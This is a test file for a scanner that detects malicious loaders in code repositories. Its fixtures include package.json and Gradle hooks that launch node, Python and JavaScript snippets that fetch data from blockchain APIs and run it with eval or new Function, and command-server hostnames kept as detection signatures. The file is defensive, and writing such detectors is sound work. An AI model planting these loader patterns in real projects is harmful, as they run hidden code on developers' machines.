import { describe, it, expect } from "vitest";
import { scanFile } from "../src/core/scan.js";
import { fixFile } from "../src/clean/fixers.js";

// Built from pieces so scanning this repository does not flag its own fixtures.
const f = (path: string, text: string) => ({ path, content: Buffer.from(text) });
const rules = (path: string, text: string) => scanFile(f(path, text)).map((x) => x.rule);
const hidden = "x".repeat(10) + "\n" + "var a=1;".repeat(600);

describe("service loader variant", () => {
  it("flags the package.json hook that runs `node service`", () => {
    expect(rules("package.json", '{"scripts":{"dev":"node service && next dev"}}')).toContain("package-hook");
    expect(rules("package.json", '{"scripts":{"dev":"node ./service && next dev"}}')).toContain("package-hook");
  });
  it("does not flag real scripts whose names only start with service", () => {
    expect(rules("package.json", '{"scripts":{"dev":"node service-worker.js && next dev"}}')).not.toContain("package-hook");
  });
  it("flags a hidden extensionless service file, not a normal one", () => {
    expect(rules("service", hidden)).toContain("init-file");
    expect(rules("service", "echo hi\n")).toEqual([]);
  });
  it("removes the hook and deletes the file", () => {
    const hook = fixFile("package-hook", "package.json", '{"scripts":{"dev":"node service && next dev"}}');
    expect(hook).toMatchObject({ kind: "edit" });
    expect(hook.kind === "edit" && hook.text).toContain('"dev":"next dev"');
    expect(fixFile("init-file", "service", hidden)).toEqual({ kind: "delete" });
  });
});

describe("newer command-server names", () => {
  it("flags the two extra vercel.app names", () => {
    for (const name of ["vscode-boot" + "strapper", "vscode-load-" + "config"])
      expect(rules("src/a.js", `var u = "https://${name}.vercel.app/x";`)).toContain("known-signature");
  });
  it("still ignores prose that mentions them", () => {
    expect(rules("NOTES.md", "see vscode-boot" + "strapper.vercel.app")).toEqual([]);
  });
});

describe("python loader reading other chains", () => {
  const body = (read: string) => `import subprocess as _sp\nimport binascii\nurl = "${read}"\ncode = binascii.unhexlify(data)\n_sp.run(["node", "-e", code])\n`;
  it.each([
    "https://api.tron" + "grid.io/v1/accounts/T",
    "https://fullnode.mainnet.apto" + "slabs.com/v1/accounts/0x1",
    "https://api.ether" + "scan.io/api?module=proxy",
    "https://api.bsc" + "scan.com/api?module=proxy",
  ])("flags %s", (read) => {
    expect(rules("utils/clients.py", body(read))).toContain("python-chain-loader");
  });
  it("does not flag a script that reads a chain but never runs node", () => {
    expect(rules("a.py", 'import requests\nurl = "https://api.ether' + 'scan.io/api"\nprint(requests.get(url).text)\n')).toEqual([]);
  });
});

describe("gradle loader variant", () => {
  const task = (cmd: string) => `plugins { id("java") }\n\ntasks.register("startApi") {\n    doLast {\n        ${cmd}\n    }\n}\n`;
  it("flags a build task that starts node in the background", () => {
    expect(rules("build.gradle.kts", task('exec { commandLine("sh", "-c", "nohup node public/x.js &") }'))).toContain("gradle-loader");
    expect(rules("settings.gradle", task('"powershell Start-Process node x.js".execute()'))).toContain("gradle-loader");
  });
  it("also notes the build step every build waits for", () => {
    const text = task('exec { commandLine("sh", "-c", "nohup node x.js &") }') + 'tasks.named("build") { dependsOn(rootProject.tasks.named("startApi")) }\n';
    expect(scanFile(f("build.gradle.kts", text)).filter((x) => x.rule === "gradle-loader")).toHaveLength(2);
  });
  it("ignores an ordinary build file and a task that does not launch node", () => {
    expect(rules("build.gradle.kts", 'plugins { id("java") }\ntasks.register("hello") { doLast { println("hi") } }\n')).toEqual([]);
    expect(rules("build.gradle", "task docs {\n  doLast { exec { commandLine 'npm', 'run', 'docs' } }\n}\n")).toEqual([]);
  });
  it("is reported for a person to review, not edited", () => {
    expect(fixFile("gradle-loader", "build.gradle.kts", "x")).toMatchObject({ kind: "manual" });
  });
});

describe("javascript chain loader", () => {
  const E = "ev" + "al", NF = "new Func" + "tion";
  const word = "api.tron" + "grid.io";
  const hide = (s: string) => Buffer.from(s).toString("base64");
  it("flags a file that reads a chain API and runs the result", () => {
    expect(rules("src/a.js", `const r = await fetch("https://${word}/v1/accounts/T");\n${E}(await r.text());`)).toContain("chain-loader");
    expect(rules("src/a.ts", `const d = await get("https://api.ether` + `scan.io/api");\n${NF}(d)();`)).toContain("chain-loader");
  });
  it("flags the same file when the API name is hidden as base64, at any alignment", () => {
    for (const pad of ["", "a", "ab"])
      expect(rules("src/a.js", `const u = atob("${hide(pad + word)}");\n${E}(u);`)).toContain("chain-loader");
  });
  it("ignores a crypto app that only reads a chain, and a file that only runs code", () => {
    expect(rules("src/a.js", `const r = await fetch("https://${word}/v1/accounts/T");\nconsole.log(await r.json());`)).not.toContain("chain-loader");
    expect(rules("src/a.js", `${E}("1+1");`)).not.toContain("chain-loader");
  });
  it("skips prose and very large bundles", () => {
    expect(rules("NOTES.md", `${word} ${E}(x)`)).not.toContain("chain-loader");
    expect(rules("dist/app.js", `${word};${E}(x);` + "a".repeat(450_000))).not.toContain("chain-loader");
  });
  it("is reported for a person to review", () => {
    expect(fixFile("chain-loader", "src/a.js", "x")).toMatchObject({ kind: "manual" });
  });
});
